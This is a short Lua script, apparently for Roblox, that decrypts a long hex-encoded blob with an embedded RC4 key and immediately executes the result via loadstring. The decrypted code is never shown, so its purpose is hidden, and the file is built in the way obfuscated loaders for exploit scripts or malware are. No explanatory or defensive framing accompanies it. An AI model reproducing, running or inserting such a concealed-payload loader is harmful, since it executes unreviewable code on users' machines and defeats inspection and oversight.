--[[ ⚓ El Capitan on top ]]
local k="d206360e01a6c2531fdebd16afcf7d0958888e9dad37239f79e46971fa0d1303"
local d="23787015e15a3d48b4b2d3bb3a89dccc08ecea744196f1032266e3141f4801b054e87f6270d0bbaef414b6f232843c295269e3f0a5838c3ed399db97d18fa38c05a4eb97800a6b12c7198679b7a7f882d1df29be6d57274eacd1a894d39b30d0ae86003aec20e5434d07b841c0730cc7ee21562cc158f43aef01435e9424da7021e7dc457fc2843094a0a806450847930e15129f76e10a1ecf864b861ff3cf92fec4f10c9fb26a66eaa35fff6f069e1f41bff888424247d0db6440328ee4b651d77927896303fb2bda94e095fff22163f4cac4bcbcdd06133cfd9826f4eecf056141a56c59f9a500e29de0b969a20c3835630e8eb79084708784650a2229dd9bcd4998e26696ecbb4674543e538e0695e8c078800ed46c78d600e184f37064e62d6805b7b30852b1772c31b311b2ad78bbac49bb16dfe83becb02bf6072caca8ab9d41574d7001a88431bfb100a8800168688aa88d2cb6c0485ec440428f6ef0f1696d0f952c8d17cc5249b1a4e5b61ff3e95e99f1cf00b0846a05695f6da01d41d3d9fd8de73e68ff1e8d32bbc5f59bc3c404f444e425e5710af45912f5f5dfce660c9f63fd7b7d593cc31c59b38f83c7984719fdffe23028c4b7f640cec20b4ab53f7f306e1aa2e1889fdd91e5d670b0e8bb703c388638f70576bab22960a9a9c7e3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
